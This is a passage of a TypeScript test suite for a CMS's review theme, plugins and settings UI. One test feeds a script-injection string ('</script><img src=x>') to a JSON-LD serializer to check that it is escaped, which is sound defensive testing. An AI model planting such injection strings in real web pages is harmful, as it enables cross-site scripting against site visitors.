    reviewAspects: [
      { label: 'Gameplay', score: 9.0 },
      { label: 'Art', score: 9.4 },
    ],
    affiliateOffers: [
      {
        store: 'Steam',
        price: '$50.00',
        originalPrice: '$100.00',
        url: 'https://store.steampowered.com/',
        highlight: true,
      },
      {
        store: 'GOG',
        price: '$60.00',
        url: 'https://www.gog.com/',
      },
    ],
  });
  assert.equal(resolved.enabled, true);
  assert.equal(resolved.score, 9.2);
  assert.equal(resolved.reviewBoxPosition, 'bottom');
  assert.equal(resolved.videoPosition, 'after-image');
  assert.equal(resolved.affiliateDiscountLabel, 'Save 50%');
  assert.equal(resolved.headerImageLink, 'https://store.steampowered.com/');
  assert.equal(resolved.affiliateOffers.length, 2);
  assert.equal(resolved.affiliateOffers[0]?.discountLabel, 'Save 50%');
  assert.equal(resolved.affiliateOffers[0]?.highlight, true);

  // 5. Cover image source switching (default-image vs auto-from-video)
  const coverDefault = resolveReviewCoverImage(
    { featuredImage: '/assets/images/review_game_cyber_odyssey.jpg' },
    resolved
  );
  assert.equal(coverDefault.primaryUrl, '/assets/images/review_game_cyber_odyssey.jpg');

  const autoResolved = resolveEntryReviewData({
    featuredImage: '/assets/images/review_game_cyber_odyssey.jpg',
    coverImageSource: 'auto-from-video',
    videoUrl: 'https://www.youtube.com/watch?v=aqz-KE-bpKQ',
  });
  const coverAuto = resolveReviewCoverImage(
    { featuredImage: '/assets/images/review_game_cyber_odyssey.jpg' },
    autoResolved
  );
  assert.equal(coverAuto.primaryUrl, 'https://img.youtube.com/vi/aqz-KE-bpKQ/maxresdefault.jpg');
  assert.equal(coverAuto.fallbackUrl, 'https://img.youtube.com/vi/aqz-KE-bpKQ/hqdefault.jpg');

  // 6. Manual Social Video block is registered by Core Pro
  assert.ok(CORE_PRO_REGISTERED_BLOCKS.some((b) => b.type === 'video'));
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerTheme(valdevraCineReviewTheme);
  kernel.registerPlugin(coreProPlugin);
  await kernel.boot();
  const snap = kernel.getSnapshot();
  assert.equal(snap.activeThemeId, 'valdevra-cine-review');
  assert.ok(snap.blocks.some((b) => b.type === 'video'));
  assert.ok(snap.entries.filter((e) => e.id.startsWith('entry-review-')).length === 6);
});

test('51. CineReview Pro audit: hardened Facebook/YouTube parsing, autoplay embeds, discount sort values, niche scoping, customizer recovery, CTA precedence, and Studio Light contrast tokens', async () => {
  const {
    buildAutoplayEmbedUrl,
    computeDiscountPercentValue,
    parseSocialVideoUrl,
    resolveEntryReviewData,
  } = await import('@cmsvaldevra/sdk');
  const {
    getCinePaletteVars,
    resolveAffiliateButtonColors,
    resolveAffiliateButtonLabel,
    resolveCineCustomizer,
    toSixDigitHex,
  } = await import('@/src/themes/valdevra-cine-review/utils');
  const { cineReviewCustomizerDefaults } = await import(
    '@/src/themes/valdevra-cine-review/customizer'
  );

  // 1. Facebook bare homepage & profile pages rejected; valid video/reel/share/fb.watch accepted
  assert.equal(parseSocialVideoUrl('https://facebook.com/').valid, false);
  assert.equal(parseSocialVideoUrl('https://www.facebook.com/someprofile').valid, false);
  assert.equal(parseSocialVideoUrl('https://www.facebook.com/groups/gaming').valid, false);
  assert.equal(parseSocialVideoUrl('https://fb.watch/abc123XYZ/').valid, true);
  assert.equal(parseSocialVideoUrl('https://www.facebook.com/watch/?v=10153231379946729').valid, true);
  assert.equal(parseSocialVideoUrl('https://www.facebook.com/reel/987654321012345').valid, true);
  assert.equal(parseSocialVideoUrl('https://www.facebook.com/page/videos/123456789012/').valid, true);
  assert.equal(parseSocialVideoUrl('https://www.facebook.com/share/v/1AbCdEfGh/').valid, true);
  assert.equal(parseSocialVideoUrl('https://www.facebook.com/share/r/1ZyXwVuTs/').valid, true);

  // 2. YouTube timestamp parsing (?t=90, ?t=1m30s, ?t=1h2m3s, ?start=45)
  const ytSec = parseSocialVideoUrl('https://www.youtube.com/watch?v=aqz-KE-bpKQ&t=90');
  assert.ok(ytSec.embedUrl?.includes('start=90'), `Expected start=90 in ${ytSec.embedUrl}`);
  const ytMinSec = parseSocialVideoUrl('https://www.youtube.com/watch?v=aqz-KE-bpKQ&t=1m30s');
  assert.ok(ytMinSec.embedUrl?.includes('start=90'), `Expected start=90 in ${ytMinSec.embedUrl}`);
  const ytHms = parseSocialVideoUrl('https://youtu.be/YE7VzlLtp-4?t=1h2m3s');
  assert.ok(ytHms.embedUrl?.includes('start=3723'), `Expected start=3723 in ${ytHms.embedUrl}`);
  const ytStart = parseSocialVideoUrl('https://www.youtube.com/watch?v=aqz-KE-bpKQ&start=45');
  assert.ok(ytStart.embedUrl?.includes('start=45'), `Expected start=45 in ${ytStart.embedUrl}`);

  // 3. Autoplay embed builder across platforms & direct video
  assert.ok(buildAutoplayEmbedUrl(ytSec)?.includes('autoplay=1'));
  assert.ok(buildAutoplayEmbedUrl(parseSocialVideoUrl('https://vimeo.com/76979871'))?.includes('autoplay=1'));
  assert.ok(
    buildAutoplayEmbedUrl(parseSocialVideoUrl('https://www.dailymotion.com/video/x84sh87'))?.includes(
      'autoplay=1'
    )
  );
  assert.ok(
    buildAutoplayEmbedUrl(parseSocialVideoUrl('https://www.twitch.tv/videos/1234567890'))?.includes(
      'autoplay=true'
    )
  );
  assert.equal(
    buildAutoplayEmbedUrl(parseSocialVideoUrl('/assets/videos/demo.mp4')),
    '/assets/videos/demo.mp4'
  );

  // 4. Numeric discount percentage computation for Biggest Savings sort
  assert.equal(computeDiscountPercentValue('$14.99', '$19.99'), 25);
  assert.equal(computeDiscountPercentValue('€49,50', '€99,00'), 50);
  assert.equal(computeDiscountPercentValue('$100', '$100'), 0);
  assert.equal(computeDiscountPercentValue('$120', '$100'), 0);
  assert.equal(computeDiscountPercentValue('', '', 'Save 35%'), 35);
  assert.ok(computeDiscountPercentValue('$1', '$1000') <= 95);

  // 5. hasExplicitNiche distinguishes real review entries from plain editorial posts
  const seed = createSeedState();
  const gameReview = seed.entries.find((e) => e.id === 'entry-review-game-1');
  const plainPost = seed.entries.find((e) => e.id === 'entry-post-1');
  assert.ok(gameReview && plainPost);
  assert.equal(resolveEntryReviewData(gameReview.fields).hasExplicitNiche, true);
  assert.equal(resolveEntryReviewData(plainPost.fields).hasExplicitNiche, false);

  // 6. resolveCineCustomizer recovers field-by-field instead of wiping all settings on one bad field
  const recovered = resolveCineCustomizer({
    reviewPreset: 'electronics',
    colorMode: 'studio-light',
    storeLayout: 'magazine-grid',
    accentColor: 'bad',
    gridColumns: '99',
  });
  assert.equal(recovered.reviewPreset, 'electronics');
  assert.equal(recovered.colorMode, 'studio-light');
  assert.equal(recovered.storeLayout, 'magazine-grid');
  assert.equal(recovered.accentColor, cineReviewCustomizerDefaults.accentColor);
  assert.equal(recovered.gridColumns, cineReviewCustomizerDefaults.gridColumns);

  // 7. Affiliate button label precedence: per-post > customized global > preset fallback > default
  assert.equal(
    resolveAffiliateButtonLabel(
      { affiliateLabel: 'Buy Direct' },
      { affiliateButtonText: 'Global Deal' },
      'Preset CTA'
    ),
    'Buy Direct'
  );
  assert.equal(
    resolveAffiliateButtonLabel(
      { affiliateLabel: '' },
      { affiliateButtonText: 'Global Deal' },
      'Preset CTA'
    ),
    'Global Deal'
  );
  assert.equal(
    resolveAffiliateButtonLabel(
      { affiliateLabel: '' },
      { affiliateButtonText: cineReviewCustomizerDefaults.affiliateButtonText },
      'Preset CTA'
    ),
    'Preset CTA'
  );
  assert.equal(
    resolveAffiliateButtonLabel(
      { affiliateLabel: '' },
      { affiliateButtonText: cineReviewCustomizerDefaults.affiliateButtonText }
    ),
    'Check Best Deal'
  );

  // 8. Affiliate button colors auto-track gradientPreset unless explicitly overridden
  const cobaltCfg = resolveCineCustomizer({ gradientPreset: 'cobalt-indigo' });
  const autoColors = resolveAffiliateButtonColors(
    {
      affiliateButtonStartColor: '',
      affiliateButtonEndColor: '',
      affiliateButtonTextColor: '',
    },
    cobaltCfg
  );
  assert.equal(autoColors.start, '#2563EB');
  assert.equal(autoColors.end, '#4F46E5');

  const customBtnCfg = resolveCineCustomizer({
    gradientPreset: 'cobalt-indigo',
    affiliateButtonStartColor: '#10B981',
    affiliateButtonEndColor: '#059669',
  });
  const overriddenColors = resolveAffiliateButtonColors(
    {
      affiliateButtonStartColor: '',
      affiliateButtonEndColor: '',
      affiliateButtonTextColor: '',
    },
    customBtnCfg
  );
  assert.equal(overriddenColors.start, '#10B981');
  assert.equal(overriddenColors.end, '#059669');

  // 9. toSixDigitHex & Studio Light semantic contrast tokens
  assert.equal(toSixDigitHex('#f0a'), '#ff00aa');
  assert.equal(toSixDigitHex('not-hex', '#123456'), '#123456');

  const lightVars = getCinePaletteVars(
    resolveCineCustomizer({
      colorMode: 'studio-light',
      gradientPreset: 'gold-bronze',
    })
  ) as Record<string, string>;
  assert.equal(lightVars['--valdevra-positive'], '#047857');
  assert.equal(lightVars['--valdevra-negative'], '#BE123C');
  const highlightHex = lightVars['--valdevra-highlight-text'];
  assert.ok(highlightHex && /^#[0-9a-fA-F]{6}$/.test(highlightHex));
  const highlightContrast = getContrastRatio(highlightHex, '#FFFFFF') ?? 0;
  assert.ok(
    highlightContrast >= 4.5,
    `Expected Studio Light highlight ${highlightHex} to meet WCAG AA (>=4.5:1) against white, got ${highlightContrast.toFixed(2)}`
  );
});

test('buildThemeSettingsSections and buildPluginSettingsSections partition all built-in and external extension fields with zero drops or duplicates', async () => {
  const assertExactPartition = (
    label: string,
    expectedKeys: string[],
    sections: ReturnType<typeof buildThemeSettingsSections>
  ) => {
    const seen: string[] = [];
    const unique = new Set<string>();
    for (const sec of sections) {
      assert.ok(sec.id.length > 0, `${label}: section id must be non-empty`);
      assert.ok(sec.label.length > 0, `${label}: section label must be non-empty`);
      assert.ok(sec.icon.length > 0, `${label}: section icon must be non-empty`);
      for (const k of sec.fieldKeys) {
        assert.equal(unique.has(k), false, `${label}: duplicate field "${k}" across sections`);
        unique.add(k);
        seen.push(k);
      }
    }
    const expectedSet = new Set(expectedKeys);
    assert.equal(
      seen.length,
      expectedSet.size,
      `${label}: expected ${expectedSet.size} unique fields, got ${seen.length}`
    );
    for (const k of expectedSet) {
      assert.equal(unique.has(k), true, `${label}: missing field "${k}" from vertical menu sections`);
    }
  };

  // 1. Verify all 10 built-in themes
  const themeIds = [
    'valdevra-cine-review',
    'valdevra-editorial-pro',
    'valdevra-minimal',
    'valdevra-obsidian',
    'valdevra-atelier-serif',
    'valdevra-midnight-ink',
    'valdevra-nordic-slate',
    'valdevra-swiss-grid',
    'valdevra-vermilion-press',
    'valdevra-core-theme',
  ];

  for (const themeId of themeIds) {
    const mod = (await import(`../../themes/${themeId}/index.tsx`)) as {
      default?: { manifest?: { id: string }; customizerSchema?: z.ZodTypeAny };
    };
    const theme = mod.default;
    assert.ok(theme && theme.manifest?.id === themeId && theme.customizerSchema, `Failed to load theme ${themeId}`);
    const fieldKeys = inspectZodObject(theme.customizerSchema).map((f) => f.key);
    const sections = buildThemeSettingsSections(themeId, fieldKeys, { includeTokensPanel: true });
    assertExactPartition(`theme:${themeId}`, fieldKeys, sections);
    assert.ok(
      sections.some((s) => s.specialPanel === 'theme-tokens'),
      `theme:${themeId} should include theme-tokens system section`
    );

    if (themeId === 'valdevra-cine-review') {
      assert.equal(fieldKeys.length, 44, 'CineReview Pro should expose 44 schema fields');
      assert.ok(sections.some((s) => s.specialPanel === 'cine-presets'));
      const fieldSections = sections.filter((s) => !s.specialPanel);
      assert.equal(fieldSections.length, 6, 'CineReview Pro should group fields into 6 vertical menus');
    }
  }

  // 2. Verify all 10 built-in plugins via real kernel settings registry
  const pluginIds = [
    'valdevra-analytics-widget',
    'valdevra-announcement-bar',
    'valdevra-author-bio',
    'valdevra-content-guard',
    'valdevra-newsletter-cta',
    'valdevra-reading-time',
    'valdevra-schema-jsonld',
    'valdevra-seo-pro',
    'valdevra-social-share',
    'valdevra-table-of-contents',
  ];

  const probeKernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });

  for (const pluginId of pluginIds) {
    const mod = (await import(`../../plugins/${pluginId}/index.tsx`)) as {
      default?: Parameters<ValdevraKernel['registerPlugin']>[0];
    };
    const plugin = mod.default;
    assert.ok(plugin && plugin.manifest?.id === pluginId, `Failed to load plugin ${pluginId}`);
    probeKernel.registerPlugin(plugin);
  }
  await probeKernel.boot();

  for (const pluginId of pluginIds) {
    if (!probeKernel.getSnapshot().enabledPlugins.includes(pluginId)) {
      await probeKernel.activatePlugin(pluginId);
    }
    const cfg = probeKernel.getPluginSettingsConfig(pluginId);
    assert.ok(cfg?.schema, `plugin:${pluginId} should expose a settings schema`);
    const fieldKeys = inspectZodObject(cfg.schema).map((f) => f.key);
    assert.ok(fieldKeys.length > 0, `plugin:${pluginId} should expose at least 1 setting field`);
    const sections = buildPluginSettingsSections(pluginId, fieldKeys, {
      includeManifestPanel: true,
    });
    assertExactPartition(`plugin:${pluginId}`, fieldKeys, sections);
    assert.ok(
      sections.some((s) => s.specialPanel === 'plugin-manifest'),
      `plugin:${pluginId} should include plugin-manifest system section`
    );
    const configSections = sections.filter((s) => !s.specialPanel);
    assert.ok(
      configSections.length >= 2,
      `plugin:${pluginId} should split into at least 2 focused vertical menus (got ${configSections.length})`
    );
  }

  // 3. Verify external/user-installed themes and plugins with heuristic fallback + duplicate input keys
  const extThemeKeys = [
    'heroLayout',
    'primaryColor',
    'primaryColor', // intentional duplicate
    'fontFamily',
    'videoAutoplay',
    'affiliateUrl',
    'reviewBadgeStyle',
    'customExperimentalFlag',
  ];
  const extThemeSections = buildThemeSettingsSections('acme-custom-theme', extThemeKeys, {
    includeTokensPanel: true,
  });
  assertExactPartition('external:theme', extThemeKeys, extThemeSections);
  assert.ok(extThemeSections.filter((s) => !s.specialPanel).length >= 3);

  const extPluginKeys = [
    'headlineText',
    'buttonLabel',
    'showOnMobile',
    'brandAccentColor',
    'apiEndpointUrl',
    'trackClicks',
    'enforceStrictGuard',
    'customToggle',
    'customToggle', // intentional duplicate
  ];
  const extPluginSections = buildPluginSettingsSections('acme-custom-plugin', extPluginKeys, {
    includeManifestPanel: false,
  });
  assertExactPartition('external:plugin', extPluginKeys, extPluginSections);
  assert.equal(
    extPluginSections.some((s) => s.specialPanel === 'plugin-manifest'),
    false
  );

  // 4. Zero-field plugin produces manifest-only cleanly without empty field sections
  const emptyPluginSections = buildPluginSettingsSections('acme-empty-plugin', [], {
    includeManifestPanel: true,
  });
  assert.equal(emptyPluginSections.length, 1);
  assert.equal(emptyPluginSections[0]?.specialPanel, 'plugin-manifest');
});

test('53. CineReview Pro 44-setting audit: zero dead keys, seeded post inheritance, accent/gradient overrides, and store label resolution', async () => {
  const fs = await import('node:fs');
  const path = await import('node:path');
  const { resolveEntryReviewData } = await import('@cmsvaldevra/sdk');
  const { cineReviewCustomizerSchema } = await import(
    '@/src/themes/valdevra-cine-review/customizer'
  );
  const {
    getCinePaletteVars,
    getHeaderScrimBackground,
    getPosterGridColumnsClass,
    resolveAffiliateButtonColors,
    resolveAffiliateButtonLabel,
    resolveAffiliateStoreLabel,
    resolveCineCustomizer,
    resolveThemeGradient,
  } = await import('@/src/themes/valdevra-cine-review/utils');

  // 1. Every single one of the 44 schema keys must be actively read in theme runtime source files
  const themeRoot = path.resolve(process.cwd(), 'src/themes/valdevra-cine-review');
  const collectFiles = (dir: string): string[] => {
    const out: string[] = [];
    for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, ent.name);
      if (ent.isDirectory()) out.push(...collectFiles(full));
      else if (/\.(ts|tsx)$/.test(ent.name) && ent.name !== 'customizer.ts') out.push(full);
    }
    return out;
  };
  const combinedSource = collectFiles(themeRoot)
    .map((f) => fs.readFileSync(f, 'utf8'))
    .join('\n');

  const allKeys = Object.keys(cineReviewCustomizerSchema.shape);
  assert.equal(allKeys.length, 44, `Expected 44 CineReview Pro settings, found ${allKeys.length}`);
  const deadKeys = allKeys.filter((k) => !combinedSource.includes(`cfg.${k}`));
  assert.deepEqual(deadKeys, [], `Unwired CineReview Pro customizer keys: ${deadKeys.join(', ')}`);

  // --valdevra-accent must also be consumed in CineReview Pro styling
  assert.ok(
    combinedSource.includes('var(--valdevra-accent)'),
    'Expected --valdevra-accent CSS variable to be actively consumed in CineReview Pro UI'
  );

  // 2. All 6 seeded review posts inherit global defaultVideoPosition, defaultReviewBoxPosition, and affiliateButtonText
  const seed = createSeedState();
  const reviewEntries = seed.entries.filter((e) => e.id.startsWith('entry-review-'));
  assert.equal(reviewEntries.length, 6);
  for (const entry of reviewEntries) {
    const customResolved = resolveEntryReviewData(entry.fields, {
      videoPosition: 'center',
      reviewBoxPosition: 'top',
    });
    assert.equal(
      customResolved.videoPosition,
      'center',
      `${entry.id} should inherit defaultVideoPosition instead of hardcoding`
    );
    assert.equal(
      customResolved.reviewBoxPosition,
      'top',
      `${entry.id} should inherit defaultReviewBoxPosition instead of hardcoding`
    );
    assert.equal(
      resolveAffiliateButtonLabel(customResolved, { affiliateButtonText: 'Buy Verified Now' }),
      'Buy Verified Now',
      `${entry.id} should inherit customized global affiliateButtonText`
    );
  }

  // Flagship hero review inherits defaultArticleFormat when customized
  const flagship = reviewEntries.find((e) => e.id === 'entry-review-game-1')!;
  assert.equal(
    resolveEntryReviewData(flagship.fields, { articleFormat: 'tutorial' }).articleFormat,
    'tutorial'
  );
  // Default remains 'review'
  assert.equal(
    resolveEntryReviewData(flagship.fields, { articleFormat: 'review' }).articleFormat,
    'review'
  );

  // 3. Explicit gradientStartColor / gradientEndColor override works even on default crimson-amber preset
  const overrideGradCfg = resolveCineCustomizer({
    gradientStartColor: '#0D9488',
    gradientEndColor: '#0284C7',
  });
  assert.equal(resolveThemeGradient(overrideGradCfg).start, '#0D9488');
  assert.equal(resolveThemeGradient(overrideGradCfg).end, '#0284C7');
  const trackedBtn = resolveAffiliateButtonColors(
    { affiliateButtonStartColor: '', affiliateButtonEndColor: '', affiliateButtonTextColor: '' },
    overrideGradCfg
  );
  assert.equal(trackedBtn.start, '#0D9488');
  assert.equal(trackedBtn.end, '#0284C7');
  assert.equal(trackedBtn.hasCustomTextColor, false);

  // Custom button text color flagged for outline-glow support
  const customTextBtn = resolveAffiliateButtonColors(
    { affiliateButtonStartColor: '', affiliateButtonEndColor: '', affiliateButtonTextColor: '' },
    resolveCineCustomizer({ affiliateButtonTextColor: '#FEF08A' })
  );
  assert.equal(customTextBtn.text, '#FEF08A');
  assert.equal(customTextBtn.hasCustomTextColor, true);

  // 4. Custom accentColor updates highlight token in both dark & Studio Light (preserving WCAG AA on white)
  const darkAccentVars = getCinePaletteVars(
    resolveCineCustomizer({ colorMode: 'cinema', accentColor: '#22D3EE' })
  ) as Record<string, string>;
  assert.equal(darkAccentVars['--valdevra-accent'], '#22D3EE');
  assert.equal(darkAccentVars['--valdevra-highlight-text'], '#22D3EE');

  const lightAccentVars = getCinePaletteVars(
    resolveCineCustomizer({ colorMode: 'studio-light', accentColor: '#FACC15' })
  ) as Record<string, string>;
  assert.equal(lightAccentVars['--valdevra-accent'], '#FACC15');
  const lightAccentHighlight = lightAccentVars['--valdevra-highlight-text']!;
  assert.ok(
    (getContrastRatio(lightAccentHighlight, '#FFFFFF') ?? 0) >= 4.5,
    `Expected darkened light highlight ${lightAccentHighlight} to pass WCAG AA on white`
  );

  // 5. resolveAffiliateStoreLabel visibly reflects custom global affiliateBrandLabel
  assert.equal(
    resolveAffiliateStoreLabel(
      { affiliateStoreName: 'Steam Official Partner' },
      { affiliateBrandLabel: 'Verified Partner Store' }
    ),
    'Steam Official Partner'
  );
  assert.equal(
    resolveAffiliateStoreLabel(
      { affiliateStoreName: 'Steam Official Partner' },
      { affiliateBrandLabel: 'Valdevra Deals' }
    ),
    'Valdevra Deals · Steam Official Partner'
  );

  // 6. Poster grid column mapping & header scrim variants
  assert.equal(getPosterGridColumnsClass('2'), 'grid-cols-2');
  assert.equal(getPosterGridColumnsClass('3'), 'grid-cols-2 sm:grid-cols-3');
  assert.equal(getPosterGridColumnsClass('4'), 'grid-cols-2 sm:grid-cols-3 lg:grid-cols-4');
  assert.notEqual(
    getHeaderScrimBackground('minimal', 'card-image'),
    getHeaderScrimBackground('bottom-bar', 'card-image')
  );
  assert.notEqual(
    getHeaderScrimBackground('cinematic-scrim', 'hero-wide'),
    getHeaderScrimBackground('minimal', 'hero-wide')
  );
});

test('Audit regression: all 10 built-in themes and all 10 plugins wire settings, contrast, slots, localization, and privacy filters cleanly', async () => {
  const fs = await import('node:fs');
  const path = await import('node:path');
  const { pickContrastingAccentText } = await import('../kernel');
  const { getPaletteOverrides, resolveCustomizer } = await import(
    '../../themes/valdevra-editorial-pro/utils'
  );
  const { estimateWords } = await import(
    '../../plugins/valdevra-reading-time/components/ReadingTimeSlots'
  );
  const { resolveAuthorBioName } = await import(
    '../../plugins/valdevra-author-bio/components/AuthorBioCard'
  );
  const { serializeSafeJsonLd } = await import(
    '../../plugins/valdevra-schema-jsonld/components/SchemaOrgComponents'
  );
  const { valdevraAnalyticsWidgetPlugin } = await import(
    '../../plugins/valdevra-analytics-widget'
  );
  const { valdevraSeoProPlugin } = await import('../../plugins/valdevra-seo-pro');
  const { valdevraMinimalTheme } = await import('../../themes/valdevra-minimal');
  const { valdevraObsidianTheme } = await import('../../themes/valdevra-obsidian');
  const { valdevraCoreTheme } = await import('../../themes/valdevra-core-theme');
  const { valdevraAtelierSerifTheme } = await import('../../themes/valdevra-atelier-serif');
  const { valdevraMidnightInkTheme } = await import('../../themes/valdevra-midnight-ink');
  const { valdevraNordicSlateTheme } = await import('../../themes/valdevra-nordic-slate');
  const { valdevraSwissGridTheme } = await import('../../themes/valdevra-swiss-grid');
  const { valdevraVermilionPressTheme } = await import('../../themes/valdevra-vermilion-press');

  // 1. Dynamic relative-luminance contrast helper for custom accent colors
  assert.equal(pickContrastingAccentText('#7C3AED'), '#FFFFFF');
  assert.equal(pickContrastingAccentText('#DC2626'), '#FFFFFF');
  assert.equal(pickContrastingAccentText('#2563EB'), '#FFFFFF');
  assert.equal(pickContrastingAccentText('#FACC15'), '#0F172A');
  assert.equal(pickContrastingAccentText('#93C5FD'), '#0F172A');
  assert.equal(pickContrastingAccentText('#FFF'), '#0F172A');
  assert.equal(pickContrastingAccentText('#111'), '#FFFFFF');

  // 2. Editorial Pro ink/paper/gallery compute accessible accentText for custom overrides
  const inkDarkAccent = getPaletteOverrides(
    resolveCustomizer({ colorMode: 'ink', accentColor: '#7C3AED' })
  ) as Record<string, string>;
  assert.equal(inkDarkAccent['--valdevra-accent-text'], '#FFFFFF');
  const inkDefault = getPaletteOverrides(
    resolveCustomizer({ colorMode: 'ink' })
  ) as Record<string, string>;
  assert.equal(inkDefault['--valdevra-accent'], '#93C5FD');
  assert.equal(inkDefault['--valdevra-accent-text'], '#0F172A');
  const paperYellow = getPaletteOverrides(
    resolveCustomizer({ colorMode: 'paper', accentColor: '#FACC15' })
  ) as Record<string, string>;
  assert.equal(paperYellow['--valdevra-accent-text'], '#0F172A');

  // 3. Reading time word count excludes JSON syntax keys and honors localization
  const sampleEntry = {
    id: 'rt-1',
    typeId: 'post',
    title: 'Hello World',
    slug: '/posts/hello',
    status: 'published' as const,
    authorId: 'user-superadmin',
    createdAt: '2026-01-01T00:00:00Z',
    updatedAt: '2026-01-01T00:00:00Z',
    fields: {},
    blocks: [
      { id: 'b1', type: 'heading', data: { level: 2, text: 'Overview Section' } },
      { id: 'b2', type: 'paragraph', data: { text: '<p>One two <strong>three</strong> four.</p>' } },
    ],
    i18n: {
      fr: {
        title: 'Bonjour',
        fields: {},
        blocks: [{ id: 'b1-fr', type: 'paragraph', data: { text: 'Un deux trois.' } }],
      },
    },
  };
  assert.equal(estimateWords(sampleEntry, 'en'), 8);
  assert.equal(estimateWords(sampleEntry, 'fr'), 4);

  // 4. Author Bio never leaks raw internal user IDs
  const superAuthor = resolveAuthorBioName('user-superadmin');
  assert.equal(superAuthor.name, 'Elena Vance');
  assert.ok(!superAuthor.name.includes('user-'));
  const unknownAuthor = resolveAuthorBioName('user-custom-42');
  assert.equal(unknownAuthor.name, 'Editorial Team');
  assert.ok(!unknownAuthor.name.includes('user-custom'));

  // 5. JSON-LD serializer escapes '<' to prevent closing script tags
  const safeJson = serializeSafeJsonLd({ headline: 'Test </script><img src=x>' });
  assert.ok(!safeJson.includes('</script>'));
  assert.ok(safeJson.includes('\\u003c/script>'));

  // 6. All 11 built-in themes pass compliance and map 100% of customizer keys into vertical sections
  const { valdevraCineReviewTheme } = await import('../../themes/valdevra-cine-review');
  const { valdevraStoreProTheme } = await import('../../themes/valdevra-store-pro');
  const allThemes = [
    valdevraStoreProTheme,
    valdevraCineReviewTheme,
    valdevraEditorialProTheme,
    valdevraMinimalTheme,
    valdevraObsidianTheme,
    valdevraCoreTheme,
    valdevraAtelierSerifTheme,
    valdevraMidnightInkTheme,
    valdevraNordicSlateTheme,
    valdevraSwissGridTheme,
    valdevraVermilionPressTheme,
  ];
  assert.equal(allThemes.length, 11);
  for (const theme of allThemes) {
    const keys = Object.keys(theme.customizerDefaults ?? {});
    const sections = buildThemeSettingsSections(theme.manifest.id, keys);
    const mapped = sections.flatMap((s) => s.fieldKeys);
    assert.equal(
      mapped.length,
      keys.length,
      `Theme ${theme.manifest.id} dropped/duplicated customizer keys`
    );
    for (const mandatorySlot of [
      'frontend.head',
      'frontend.header',
      'frontend.beforeContent',
      'frontend.sidebar',
      'frontend.afterContent',
      'frontend.footer',
    ]) {
      assert.ok(
        theme.manifest.supports.widgetAreas?.includes(mandatorySlot),
        `Theme ${theme.manifest.id} missing mandatory widget area ${mandatorySlot}`
      );
    }
  }

  // 7. Analytics ignoreAdminReferrers skips /admin paths, admin SPA referrers, and admin document referrers
  const seed = createSeedState();
  seed.activeThemeId = 'valdevra-minimal';
  seed.enabledPlugins = ['valdevra-analytics-widget', 'valdevra-seo-pro'];
  seed.installedPlugins = ['valdevra-analytics-widget', 'valdevra-seo-pro'];
  const adapter = new MemoryDataAdapter(seed);
  const kernel = new ValdevraKernel({
    adapter,
    disableBroadcast: true,
  });
  kernel.registerTheme(valdevraMinimalTheme);
  kernel.registerPlugin(valdevraAnalyticsWidgetPlugin);
  kernel.registerPlugin(valdevraSeoProPlugin);
  await kernel.boot();

  await kernel.updatePluginSettings('valdevra-analytics-widget', {
    enableTracking: true,
    maxTopRoutes: 5,
    ignoreAdminReferrers: true,
  });
  await kernel.hooks.doAction('frontend:routeChanged', {
    pathname: '/posts/public-a',
    referrer: 'https://example.com/search',
  });
  await kernel.hooks.doAction('frontend:routeChanged', {
    pathname: '/posts/from-admin',
    referrer: 'http://localhost:3000/admin/themes',
  });
  await kernel.hooks.doAction('frontend:routeChanged', {
    pathname: '/posts/from-spa-admin',
    previousPathname: '/admin/plugins',
    referrer: '/admin/plugins',
  });
  await kernel.hooks.doAction('frontend:routeChanged', {
    pathname: '/admin/dashboard',
    referrer: '',
  });
  const savedAfterFilter = await adapter.loadState();
  const trafficFiltered = savedAfterFilter?.pluginStorage['valdevra-analytics-widget']?.data
    ?.traffic as { totalViews: number; routes: Record<string, number> };
  assert.equal(trafficFiltered.totalViews, 1);
  assert.equal(trafficFiltered.routes['/posts/public-a'], 1);

  // When ignoreAdminReferrers is disabled, admin-referred visit is counted
  await kernel.updatePluginSettings('valdevra-analytics-widget', {
    enableTracking: true,
    maxTopRoutes: 5,
    ignoreAdminReferrers: false,
  });
  await kernel.hooks.doAction('frontend:routeChanged', {
    pathname: '/posts/from-admin',
    referrer: 'http://localhost:3000/admin/themes',
  });
  const savedAfterAll = await adapter.loadState();
  const trafficAll = savedAfterAll?.pluginStorage['valdevra-analytics-widget']?.data
    ?.traffic as { totalViews: number; routes: Record<string, number> };
  assert.equal(trafficAll.totalViews, 2);

  // 8. Kernel getFrontendTokenStyles computes accessible accentText on custom override
  await kernel.updateThemeCustomizer('valdevra-minimal', {
    showSidebar: true,
    heroLayout: 'split',
    accentColor: '#FACC15',
    containerWidth: '960px',
  });
  const minimalVars = kernel.getFrontendTokenStyles() as Record<string, string>;
  assert.equal(minimalVars['--valdevra-accent'], '#FACC15');
  assert.equal(minimalVars['--valdevra-accent-text'], '#0F172A');
  assert.equal(minimalVars['--valdevra-container-max'], '960px');

  // 9. SEO Pro honors localized seoTitle & seoDescription when locale is passed
  const frEntry = {
    ...sampleEntry,
    fields: { seoTitle: 'English SEO', seoDescription: 'English desc' },
    i18n: {
      fr: {
        title: 'Titre FR',
        fields: { seoTitle: 'SEO Français', seoDescription: 'Desc FR' },
        blocks: [],
      },
    },
  };
  const seoMetaFr = kernel.hooks.applyFilters(
    'frontend:renderMeta',
    { title: 'Titre FR', description: '', tags: [] as { name: string; content: string }[] },
    { entry: frEntry, pathname: '/posts/hello', locale: 'fr' }
  );
  assert.ok(seoMetaFr.title.startsWith('SEO Français'));
  assert.equal(seoMetaFr.description, 'Desc FR');

  // 10. Source audit: EditorialHome renders heroActionLabel in all 3 layouts & CineReview wires before-review dynamically
  const editorialHomeSrc = fs.readFileSync(
    path.resolve('src/themes/valdevra-editorial-pro/components/EditorialHome.tsx'),
    'utf8'
  );
  const heroActionOccurrences = (editorialHomeSrc.match(/cfg\.heroActionLabel/g) ?? []).length;
  assert.equal(heroActionOccurrences, 3, 'Expected heroActionLabel in broadsheet, curatorial, and minimal');

  const cineSingleSrc = fs.readFileSync(
    path.resolve('src/themes/valdevra-cine-review/templates/SingleTemplate.tsx'),
    'utf8'
  );
  assert.ok(cineSingleSrc.includes("beforeReviewAnchor === 'top'"));
  assert.ok(cineSingleSrc.includes("beforeReviewAnchor === 'center'"));
